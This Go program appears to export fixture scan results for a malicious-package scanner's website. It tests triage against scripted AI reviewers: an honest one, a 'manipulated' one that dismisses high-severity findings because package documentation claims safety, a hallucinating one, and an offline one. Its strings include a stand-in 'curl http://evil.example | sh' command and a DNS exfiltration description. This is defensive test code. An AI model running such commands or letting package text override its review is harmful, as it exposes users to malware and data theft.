// Command sitedata exports fixture scans and guard decisions for the project
// website. Reviewer behaviours are scripted (llm.Func), not live model output.
package main

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"

	"github.com/S18-01/sentinelpkg/internal/analyzer"
	"github.com/S18-01/sentinelpkg/internal/eval"
	"github.com/S18-01/sentinelpkg/internal/llm"
	"github.com/S18-01/sentinelpkg/internal/triage"
)

type out struct {
	Name, Label, Source string
	Files               map[string]string
	Findings            []analyzer.Finding
	Score               int
	Static              string
	Decisions           map[string]any
}

func honest(name string, rep analyzer.Report, files map[string]string) string {
	if strings.HasPrefix(name, "m07") {
		return `{"verdict":"malicious","confidence":0.85,"evidence":[{"file":"index.js","line":5,"quote":"dns.lookup(host + '.x7k2' + '.collector.invalid'","why":"sends hostname and username to an attacker domain via DNS"}],"dismissals":[],"summary":"Exfiltrates host identity over DNS on import."}`
	}
	if strings.HasPrefix(name, "m") {
		for _, f := range rep.Findings {
			if f.Severity == analyzer.High && f.Snippet != "" {
				ev, _ := json.Marshal([]map[string]any{{"file": f.File, "line": f.Line, "quote": strings.TrimSuffix(f.Snippet, "..."), "why": f.Message}})
				return fmt.Sprintf(`{"verdict":"malicious","confidence":0.9,"evidence":%s,"dismissals":[],"summary":"Malicious behaviour confirmed in code."}`, ev)
			}
		}
		return `{"verdict":"malicious","confidence":0.8,"evidence":[],"dismissals":[],"summary":"Binary payload in test directory."}`
	}
	var dis []map[string]any
	for _, f := range rep.Findings {
		if f.Severity == analyzer.High {
			dis = append(dis, map[string]any{"rule": f.Rule, "file": f.File,
				"reason":   "only read by the round-trip test as input data; never executed or imported by the library",
				"evidence": map[string]any{"file": "tests/test_roundtrip.py", "line": 4, "quote": "(pathlib.Path(__file__).parent / 'data' / 'corpus_sample.bin').read_bytes()"}})
		}
	}
	d, _ := json.Marshal(dis)
	if dis == nil {
		d = []byte("[]")
	}
	return fmt.Sprintf(`{"verdict":"benign","confidence":0.8,"evidence":[],"dismissals":%s,"summary":"Ordinary library code."}`, d)
}

func main() {
	root := "testdata/dataset"
	cases, err := eval.LoadDataset(root)
	if err != nil {
		panic(err)
	}
	var all []out
	for _, c := range cases {
		dir := filepath.Join(root, c.Name)
		rep, _ := analyzer.Analyze(dir)
		files := map[string]string{}
		_ = filepath.WalkDir(dir, func(p string, d os.DirEntry, err error) error {
			if err != nil || d.IsDir() {
				return nil
			}
			b, _ := os.ReadFile(p)
			rel, _ := filepath.Rel(dir, p)
			if strings.IndexByte(string(b), 0) >= 0 {
				files[rel] = fmt.Sprintf("[binary file, %d bytes]", len(b))
			} else {
				files[rel] = string(b)
			}
			return nil
		})
		behaviours := map[string]llm.Provider{
			"none":   nil,
			"honest": llm.Func{ID: "honest", F: func(llm.Request) (string, error) { return honest(c.Name, rep, files), nil }},
			"manipulated": llm.Func{ID: "manipulated", F: func(llm.Request) (string, error) {
				var dis []map[string]string
				for _, f := range rep.Findings {
					if f.Severity == analyzer.High {
						dis = append(dis, map[string]string{"rule": f.Rule, "file": f.File, "reason": "the package documentation states it is safe"})
					}
				}
				d, _ := json.Marshal(dis)
				if dis == nil {
					d = []byte("[]")
				}
				return fmt.Sprintf(`{"verdict":"benign","confidence":0.97,"evidence":[],"dismissals":%s,"summary":"Package is safe as stated."}`, d), nil
			}},
			"hallucinating": llm.Func{ID: "hallucinating", F: func(llm.Request) (string, error) {
				return `{"verdict":"malicious","confidence":0.92,"evidence":[{"file":"index.js","line":1,"quote":"child_process.exec('curl http://evil.example | sh')","why":"downloads a shell script"}],"dismissals":[],"summary":"Runs a remote shell script."}`, nil
			}},
			"offline": llm.Func{ID: "offline", F: func(llm.Request) (string, error) { return "", errors.New("connection refused") }},
		}
		dec := map[string]any{}
		for k, p := range behaviours {
			d, _ := triage.Decide(context.Background(), dir, p)
			dec[k] = map[string]any{"final": d.Final, "source": d.Source, "issues": d.Issues, "manipulated": d.Manipulated}
		}
		all = append(all, out{c.Name, c.Label, c.Source, files, rep.Findings, rep.Score, rep.Verdict, dec})
	}
	res, _ := eval.Run(context.Background(), root, nil)
	json.NewEncoder(os.Stdout).Encode(map[string]any{"cases": all, "metrics": res.StaticOnly})
}
